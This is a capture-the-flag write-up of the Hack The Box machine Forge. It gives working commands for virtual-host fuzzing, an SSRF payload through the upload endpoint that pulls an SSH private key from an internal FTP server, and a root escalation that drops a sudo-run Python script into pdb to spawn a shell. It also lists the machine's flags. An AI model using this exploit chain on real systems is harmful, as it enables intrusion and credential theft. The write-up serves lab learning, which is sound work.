
# HTB Forge Writeup
![](images/1.png)
## Machine Information

  Item                   Value
  ---------------------- -------------------
  Platform               Hack The Box
  Machine                Forge
  Target IP              `10.129.6.252`
  Domain                 `forge.htb`
  Discovered subdomain   `admin.forge.htb`
  Attacker username      `iamwhoiam`
  Attacker hostname      `stp369`
  Initial SSH user       `user`
  Privilege escalation   `root`

> The attacker username (`iamwhoiam`), attacker hostname (`stp369`), and
> target IP (`10.129.6.252`) are retained exactly as provided.

------------------------------------------------------------------------

## 1. Port Scanning

Started with an Nmap scan to identify open ports and services.

``` bash
nmap -sC -sV -p 1-1000 -T4 10.129.6.252
```
![](images/2.png)
### Results

``` text
PORT    STATE    SERVICE        VERSION
21/tcp  filtered ftp
22/tcp  open     ssh            OpenSSH 8.2p1 Ubuntu 4ubuntu0.3
80/tcp  open     http           Apache httpd 2.4.41 (Ubuntu)
```

The web server redirected requests to `http://forge.htb`.

## 2. Configure `/etc/hosts`

Added the target hostname to `/etc/hosts`:

``` bash
echo "10.129.6.252 forge.htb" | sudo tee -a /etc/hosts
```
![](images/3.png)

Using `tee -a` appends the entry without overwriting existing entries.

## 3. Virtual Host Enumeration

Used WFuzz to discover virtual hosts:

``` bash
wfuzz -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
-H "Host: FUZZ.forge.htb" --sc 200 10.129.6.252
```


### Result

``` text
ID           Response   Lines    Word       Chars       Payload
000000030:   200        1 L      4 W        27 Ch       "admin"
```

Discovered virtual host:

``` text
admin.forge.htb
```

Added it to `/etc/hosts`:
![](images/6.png)
``` bash
echo "10.129.6.252 admin.forge.htb" | sudo tee -a /etc/hosts
```

## 4. Enumerating the Website
![](images/6.png)
Checked the discovered upload page:
![](images/8.png)
![](images/9.png)
``` bash
curl http://forge.htb/uploads/KqjsoSbHqbBGdQ8pblME
```


The page displayed:

``` text
<html>
<head>
    <title>Admin Portal</title>
</head>
<body>
    <link rel="stylesheet" type="text/css" href="/static/css/main.css">
    <header>
            <nav>
                <h1 class=""><a href="/">Portal home</a></h1>
                <h1 class="align-right margin-right"><a href="/announcements">Announcements</a></h1>
                <h1 class="align-right"><a href="/upload">Upload image</a></h1>
            </nav>
    </header>
    <br><br><br><br>
    <br><br><br><br>
    <center><h1>Welcome Admins!</h1></center>
</body>
</html>
```

Tried accessing the admin announcements endpoint directly:
![](images/10.png)
``` bash
curl http://admin.forge.htb/announcements
```

Response:

``` text
Only localhost is allowed!
```

This indicated that the admin endpoint was restricted to localhost
requests.

## 5. Discovering FTP Credentials

Another uploaded page exposed announcements:
![](images/11.png)
``` bash
curl http://forge.htb/uploads/nlsBL4LdraVVwwBpVfJj
```
![](images/12.png)
The announcements contained these important details:

``` text
An internal ftp server has been setup with credentials as user:heightofsecurity123!

The /upload endpoint now supports ftp, ftps, http and https protocols for uploading from url.

The /upload endpoint has been configured for easy scripting of uploads, and for uploading an image, one can simply pass a url with ?u=<url>.
```

Discovered FTP credentials:

``` text
Username: user
Password: heightofsecurity123!
```

The `/upload` endpoint accepted a URL through its `u` parameter and
supported FTP, FTPS, HTTP, and HTTPS. This suggested that the server
fetched remote resources on behalf of the requester, making the endpoint
worth investigating for SSRF.

## 6. Accessing the Internal FTP Service Through the Upload Endpoint

Because direct access to the admin endpoint was restricted, used the
URL-fetching functionality on the admin virtual host to request an
internal FTP resource.

Requested the FTP root:
![](images/13.png)
``` text
http://admin.forge.htb/upload?u=ftp://user:heightofsecurity123!@127.0.1.1/
```

The application returned an uploaded-file URL:

``` text
http://forge.htb/uploads/6LPiQCQihkXHdqooLBCN
```
![](images/14.png)
Then requested the SSH private key path:

``` text
http://admin.forge.htb/upload?u=ftp://user:heightofsecurity123!@127.0.1.1/.ssh/id_rsa
```

The application returned:
![](images/15.png)
``` text
curl http://forge.htb/uploads/HfAA8jvvP0oUDUpn04vN
```

The uploaded response contained the SSH private key. Saved the key
locally, set restrictive permissions, and used it to connect as `user`:
![](images/16.png)
``` bash
chmod 600 id_rsa
ssh -i id_rsa user@10.129.6.252
```

## 7. User Access

After obtaining SSH access, checked the user flag:
![](images/17.png)
![](images/18.png)
``` bash
cat user.txt
```

User flag:

``` text
f3e95d117b9887df4bf0445b2f17b084
```

## 8. Sudo Privilege Enumeration

Checked the commands available through sudo:
![](images/19.png)
``` bash
sudo -l
```

Output:

``` text
User user may run the following commands on forge:
    (ALL : ALL) NOPASSWD: /usr/bin/python3 /opt/remote-manage.py
```

The `user` account could execute `/opt/remote-manage.py` as root without
a password.

## 9. Inspecting `remote-manage.py`

Read the script:

``` bash
cat /opt/remote-manage.py
```

Relevant code:

``` python
#!/usr/bin/env python3
import socket
import random
import subprocess
import pdb

port = random.randint(1025, 65535)

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(('127.0.0.1', port))
    sock.listen(1)
    print(f'Listening on localhost:{port}')
    (clientsock, addr) = sock.accept()
    clientsock.send(b'Enter the secret passsword: ')
    if clientsock.recv(1024).strip().decode() != 'secretadminpassword':
        clientsock.send(b'Wrong password!\\n')
    else:
        clientsock.send(b'Welcome admin!\\n')
        while True:
            clientsock.send(b'\\nWhat do you wanna do: \\n')
            clientsock.send(b'[1] View processes\\n')
            clientsock.send(b'[2] View free memory\\n')
            clientsock.send(b'[3] View listening sockets\\n')
            clientsock.send(b'[4] Quit\\n')
            option = int(clientsock.recv(1024).strip())
            if option == 1:
                clientsock.send(subprocess.getoutput('ps aux').encode())
            elif option == 2:
                clientsock.send(subprocess.getoutput('df').encode())
            elif option == 3:
                clientsock.send(subprocess.getoutput('ss -lnt').encode())
            elif option == 4:
                clientsock.send(b'Bye\\n')
                break
except Exception as e:
    print(e)
    pdb.post_mortem(e.__traceback__)
finally:
    quit()
```

Important observations:

-   The service binds to `127.0.0.1` and chooses a random TCP port.
-   It accepts the hardcoded password `secretadminpassword`.
-   It converts the client's menu input to an integer using `int(...)`.
-   If a non-numeric value is sent, the conversion raises an exception.
-   The exception handler invokes `pdb.post_mortem(...)`, opening the
    Python debugger in the privileged process.

## 10. Root Privilege Escalation Through PDB

Started the script with sudo:
![](images/20.png)
``` bash
sudo /usr/bin/python3 /opt/remote-manage.py
```

Example output:

``` text
Listening on localhost:63963
```

Connected to the local service from another shell:
![](images/21.png)
``` bash
nc localhost 63963
```

Entered the hardcoded password:

``` text
secretadminpassword
```

After receiving the menu, sent a non-numeric value:

``` text
os.system
```

This caused the following exception:

``` text
invalid literal for int() with base 10: b'os.system'
```

The exception handler dropped execution into PDB:
![](images/23.png)
``` text
> /opt/remote-manage.py(27)()
-> option = int(clientsock.recv(1024).strip())
(Pdb)
```

At the `(Pdb)` prompt, executed:

``` python
import os; os.system("/bin/sh")
```

The first attempt used typographic quotation marks and produced a syntax
error. Python requires normal straight quotes (`"` or `'`).

The shell opened with root privileges.
![](images/24.png)
Verified access:

``` bash
id
```

``` text
uid=0(root) gid=0(root) groups=0(root)
```

``` bash
whoami
```

``` text
root
```

Retrieved the root flag:

``` bash
cat /root/root.txt
```

Root flag:

``` text
03f908c69db38f32b536c975314e5a3b
```

------------------------------------------------------------------------
![](images/25.png)
## 11. Flags

  Flag   Value
  ------ ------------------------------------
  User   `f3e95d117b9887df4bf0445b2f17b084`
  Root   `03f908c69db38f32b536c975314e5a3b`

## 12. Attack Path Summary

1.  Scanned target `10.129.6.252` and identified SSH and HTTP.
2.  Added `forge.htb` to `/etc/hosts`.
3.  Used WFuzz to discover `admin.forge.htb`.
4.  Found FTP credentials in the announcements page.
5.  Identified that `/upload?u=` fetched URLs using supported protocols.
6.  Used the admin upload endpoint to retrieve an internal FTP resource,
    including the SSH private key.
7.  Connected through SSH as `user` and captured `user.txt`.
8.  Found that `user` could run `/opt/remote-manage.py` as root without
    a password.
9.  Triggered the script's exception handler by sending non-numeric menu
    input.
10. Used the resulting PDB prompt to spawn a root shell and read
    `root.txt`.

## 13. Key Learning Points

-   **Virtual Host Enumeration:** WFuzz can discover hidden hostnames by
    fuzzing the HTTP `Host` header.
-   **SSRF:** A URL-fetching upload feature can expose internal services
    when it accepts attacker-controlled URLs.
-   **Sensitive File Exposure:** Internal FTP access can expose files
    such as SSH private keys.
-   **Sudo Misconfiguration:** A root-run Python script should be
    reviewed for unsafe exception handling and debugger exposure.
-   **Python PDB:** Leaving `pdb.post_mortem()` reachable in a
    privileged program can expose an interactive debugger with the
    privileges of that program.
